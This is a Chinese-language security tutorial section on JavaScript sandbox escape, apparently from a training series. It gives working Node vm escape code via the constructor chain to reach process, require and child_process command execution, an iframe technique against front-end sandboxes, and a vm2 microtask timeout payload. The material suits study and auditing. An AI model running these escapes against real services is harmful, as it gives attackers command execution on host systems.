沙箱逃逸
========================================

本节导学
----------------------------------------
学完这一节，你能分清前端沙箱与服务端沙箱各自的边界，能在 Node 的 ``vm`` 模块里用几行代码拿到 ``process``，并能判断 vm2 的版本与超时机制薄弱在哪。
前置知识：``this`` 与 ``constructor`` 属性、``Function`` 构造器的求值作用域、Promise 与微任务（见 ``javascript/async``）。
工作中它出现在：审计在线代码执行、公式与规则引擎、插件系统；评估"我们上了沙箱"这句话到底挡住了什么。

原理
----------------------------------------
沙箱要回答一个问题：受控代码能碰到多少个对象。JavaScript 里每个对象都带一条通往构造函数的引用，构造函数再带一条通往 ``Function`` 的引用；只要这条链没断，就能从沙箱内部造出一个属于外部 realm 的函数。
类比：把客人锁进房间，但房间里放着能拨外线的电话；号码簿（``constructor`` 链）还在，锁门就没有意义。
因果链：沙箱只换执行上下文，不换内建对象原型 → 沙箱内对象的 ``constructor`` 仍指回宿主 realm 的 ``Object`` → ``Object.constructor`` 就是 ``Function`` → 用它编译一段字符串 → 字符串里的 ``process`` 是宿主的真对象。
隔离做得彻底时（例如独立进程或独立 V8 isolate），这条链会跨过一条真正的边界，逃逸就从"改属性"变成"打破进程"。

分类与判断
----------------------------------------
按位置分，判据是"边界由谁维护"。
- 前端沙箱：靠删 ``eval``、改写 ``Function.prototype.constructor`` 维持，边界在同一个渲染进程内
- 服务端沙箱：``vm`` 只换上下文，vm2 在上下文外加钩子，isolated-vm 走独立 isolate
按手法分，判据是拿到宿主的哪个原语。
- 构造链逃逸：``this.constructor.constructor``，最通用
- 环境重建：新建 iframe 或新 realm，拿一份没被改过的内建对象
- 时序逃逸：用 Promise、定时器在检查点之外继续执行
按后果分：读到 ``process`` 就能读文件，能 ``require`` 就能起子进程，只能读到宿主对象则多为信息泄露。

前置知识速查
----------------------------------------
- ``({}).constructor`` 是 ``Object``，``Object.constructor`` 是 ``Function``
- ``Function("return 1")()`` 在全局作用域求值，看不到调用点的局部变量
- ``vm.runInNewContext(code, sandbox)`` 里的 ``this`` 就是沙箱对象
- 新上下文默认不含 ``require``、``process``、``module``、``global``
- 微任务在同一个宏任务内清空，``timeout`` 只能打断同步执行

环境准备
----------------------------------------
- Node.js 18 以上，两个实验文件：``vm1.js`` 与 ``vm2demo.js``
- 对照环境：``npm i vm2@3.9.16`` 与最新版各装一次，用来看版本边界
- 浏览器：Chrome DevTools，用于前端沙箱部分
- 靶场：一个把用户表达式交给 ``runInNewContext`` 的本地接口，端口写 PORT

第一步：先确认沙箱里没有 process
----------------------------------------
::

    const vm = require("vm");
    const sandbox = {};
    console.log(vm.runInNewContext("typeof process", sandbox));
    console.log(vm.runInNewContext("typeof require", sandbox));

应看到：两行都是 ``undefined``。这是"表层的墙"，说明上下文确实换了，但不等于对象图被切断。

第二步：顺着构造链拿回 process
----------------------------------------
::

    const vm = require("vm");
    const sandbox = {};
    const r = vm.runInNewContext(`
      const ForeignObject = this.constructor;
      const ForeignFunction = ForeignObject.constructor;
      const proc = ForeignFunction("return process")();
      const req = proc.mainModule.require;
      req("fs").existsSync("/") ? "ESCAPED" : "no";
    `, sandbox);
    console.log(r);

应看到：``ESCAPED``。``this.constructor`` 是沙箱外的 ``Object``，它的 ``constructor`` 是 ``Function``，编译出的函数属于宿主 realm，``process`` 就在眼前。
拿到 ``process`` 之后，``req("child_process").execSync(CMD)`` 就是命令执行，与 ``javascript/misc`` 的命令执行部分直接衔接。

第三步：换一条 require 路径比对版本
----------------------------------------
::

    const r = vm.runInNewContext(`
      const F = this.constructor.constructor;
      const p = F("return process")();
      typeof p.binding === "function" ? "has binding" : "no binding";
    `, sandbox);
    console.log(r);

应看到：新版 Node 输出 ``no binding``，因为 ``process.binding`` 已移除。这条现象提示一条工程判断：老资料里的原语会失效，逃逸脚本必须按目标运行时改写。

第四步：前端沙箱为什么靠 iframe 破
----------------------------------------
前端沙箱通常做三件事：删 ``eval``、把 ``Function.prototype.constructor`` 改成抛错、顺带处理 ``GeneratorFunction`` 与 ``AsyncFunction``。
::

    const f = document.createElement("iframe");
    f.style.display = "none";
    document.body.appendChild(f);
    const w = f.contentWindow;
    console.log(w.eval("1+1"));

应看到：控制台打印 ``2``。新 iframe 的内建对象是干净的，原来那些改写只作用于原 realm。

第五步：vm2 的时序问题
----------------------------------------
旧版 vm2 允许受控代码挂微任务，``timeout`` 到点后微任务仍在同一轮里继续跑，于是"已经判定超时"之后代码还在执行。
::

    const vm = require("vm");
    vm.runInNewContext(
      'Promise.resolve().then(()=>{while(1){}}); while(1){}',
      { console: { log(){} } },
      { timeout: 5 }
    );

应看到：进程被拖死，而不是干净地抛出超时。这条现象本身就是"超时不等于隔离"的证据。实验时用独立进程并加外部超时，别在主 shell 里跑。

验证与判读
----------------------------------------
- 成功标志：沙箱返回值里出现宿主真实对象，例如 ``process.pid``、``fs`` 的方法、或 ``typeof require === "function"``。
- 失败先查三件事：是否用了 isolated-vm 这类真隔离、传入的沙箱对象是否自带干净原型、超时是否由外部 watchdog 而非库自身负责。
- 判读技巧：先打印 ``typeof process``，再打印 ``this.constructor.constructor === Function``，两行就能说明这条链通不通。

常见坑
----------------------------------------
- 以为删掉 ``global.process`` 就安全：构造链还在，删全局对象挡不住。
- 只看同步代码：Promise、``queueMicrotask``、``process.nextTick`` 都在检查点之外。
- 同一个沙箱对象反复执行：上一次留下的原型污染会让下一次判读失真。
- 把 iframe 当万能：跨域 iframe 的 ``contentWindow`` 访问受限，只有同源才有意义。
- 逃逸成功却没准备回连：命令执行了但结果出不来，等于没拿到东西。

练习
----------------------------------------
1. 在第二步基础上，不用 ``mainModule``，另找一条从 ``process`` 拿到 ``require`` 的路。
2. 写一个只注入 ``console`` 的沙箱，尝试在受控代码里伪造宿主看到的输出，并说明危害。
3. 用 isolated-vm 重做第二步，记录失败时的报错原文。
4. 造一个"每次执行前重置沙箱对象"的服务，说明它为什么仍然不够。
5. 前端侧：在删掉 ``eval`` 的页面里，用 iframe 或 ``srcdoc`` 拿到干净 realm，写出完整步骤与判读方法。

小结
----------------------------------------
沙箱换的是上下文，不是内建对象。只要代码还能走到 ``constructor`` 链，就还能造出宿主 realm 的函数；判断沙箱强弱，看它有没有把这条链和微任务一起管住。

参考链接
----------------------------------------
- `Node.js vm 模块文档 <https://nodejs.org/api/vm.html>`_
- `vm2 项目与安全公告 <https://github.com/patriksimek/vm2>`_
- `isolated-vm <https://github.com/laverdet/isolated-vm>`_
